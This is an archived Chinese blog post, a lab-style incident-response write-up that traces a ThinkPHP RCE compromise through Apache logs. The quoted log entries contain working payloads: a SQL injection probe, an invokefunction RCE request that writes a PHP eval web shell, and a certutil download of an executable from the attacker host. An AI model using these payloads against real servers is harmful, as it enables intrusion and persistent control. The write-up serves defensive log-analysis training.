---
title: 应急响应_thinkphpRCE日志分析
author: 凉墨
blog_name: Liangmo_sec
blog_url: https://liangmosec.github.io/
source_url: https://liangmosec.github.io/2025/04/24/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94-thinkphpRCE%E6%97%A5%E5%BF%97%E5%88%86%E6%9E%90
published_at: '2025-04-23'
archived_at: '2027-01-01'
category: 07-blueteam-defense
tags: []
summary: 简介12345678账号：Administrator 密码：Admin1231.请提交攻击者攻击成功的第一时间2.请提交攻击者的浏览器版本3.请提交攻击者目录扫描所使用的工具名称4.找到攻击者写入的恶意后门文件，提交文件名（完整路径）5.请提交攻击者通过漏洞从远程黑客主机服务器下载的程序名称，并将保存的文件绝对路径作为...
license: 版权归原作者所有
content_hash: sha256:acb447835c0315f26a733f723dd60cdecd3aefe464aea355fcc9821cd5f22964
---

> **原文标题**：应急响应_thinkphpRCE日志分析
> **作者 / 博客**：凉墨（[Liangmo_sec](https://liangmosec.github.io/)）
> **原文链接**：<https://liangmosec.github.io/2025/04/24/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94-thinkphpRCE%E6%97%A5%E5%BF%97%E5%88%86%E6%9E%90>
> **发布日期**：2025-04-23 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 简介

```
账号：Administrator 密码：Admin123
1.请提交攻击者攻击成功的第一时间
2.请提交攻击者的浏览器版本
3.请提交攻击者目录扫描所使用的工具名称
4.找到攻击者写入的恶意后门文件，提交文件名（完整路径）
5.请提交攻击者通过漏洞从远程黑客主机服务器下载的程序名称，并将保存的文件绝对路径作为FLAG提交（包含文件名）
6.请提交攻击者执行过几次修改文件访问权限的命令
7.请指出可疑进程采用的自动启动的方式
```

### 1.请提交攻击者攻击成功的第一时间

> 启动发现phpStudy存在Apache+Mysql
> 日志目录：C:\phpStudy\PHPTutorial\Apache\logs

![image-20250424010703438](./images/01.png)

![image-20250424020553288](./images/02.webp)

```
172.16.1.242 - - [10/Jul/2023:22:00:23  0800] "GET /yxcms/index.php?r=default/news/content&id=16' and 1=2 # HTTP/1.1" 404 2373 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36"
172.16.1.242 - - [10/Jul/2023:22:00:23  0800] "GET /yxcms/public/images/404.jpg HTTP/1.1" 200 3204 "http://172.16.1.206/yxcms/index.php?r=default/news/content&id=16' and 1=2 #" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36"
10/Jul/2023:22:00:23
```

### 2.请提交攻击者的浏览器版本

```
由1得 Chrome/114.0.0.0
```

### 3.请提交攻击者目录扫描所使用的工具名称

![image-20250424021515101](./images/03.webp)

```
DIRSEARCH
```

### 4.找到攻击者写入的恶意后门文件，提交文件名（完整路径）

`cat access.log|grep "172.16.1.242"|grep "POST"`

![image-20250424022020889](./images/04.webp)

```
172.16.1.242 - - [10/Jul/2023:22:17:24  0800] "GET /index.php?s=index/think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]= echo "<?php @eval($_POST[cmd]);?>" > "C:/phpStudy/PHPTutorial/WWW/public/config.php" HTTP/1.1" 200 - "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36"
C:/phpStudy/PHPTutorial/WWW/public/config.php
```

### 5.请提交攻击者通过漏洞从远程黑客主机服务器下载的程序名称，并将保存的文件绝对路径作为FLAG提交（包含文件名）

`cat access.log|grep "172.16.1.242"|grep "system&vars"`

![image-20250424022607186](./images/05.webp)

```
172.16.1.242 - - [10/Jul/2023:22:40:58  0800] "GET /index.php?s=index/think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=certutil -urlcache -split -f http://172.16.1.242/systemd.exe C:/windows/systemd.exe HTTP/1.1" 200 109 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36"
C:/windows/systemd.exe
```

### 6.请提交攻击者执行过几次修改文件访问权限的命令

```
由5得
172.16.1.242 - - [10/Jul/2023:22:43:53  0800] "GET /index.php?s=index/think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=C:/windows/systemd.exe HTTP/1.1" 200 - "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36"172.16.1.242 - - [10/Jul/2023:22:57:53  0800] "GET /index.php?s=index/think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=cacls C:/windows/systemd.exe /G Everyone:F /e HTTP/1.1" 200 70 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36"
cacls C:/windows/systemd.exe /G Everyone:F /e
1次
```

### 7.请指出可疑进程采用的自动启动的方式

`msconfig`

![image-20250424024840049](./images/06.webp)

```
开机自启动
```
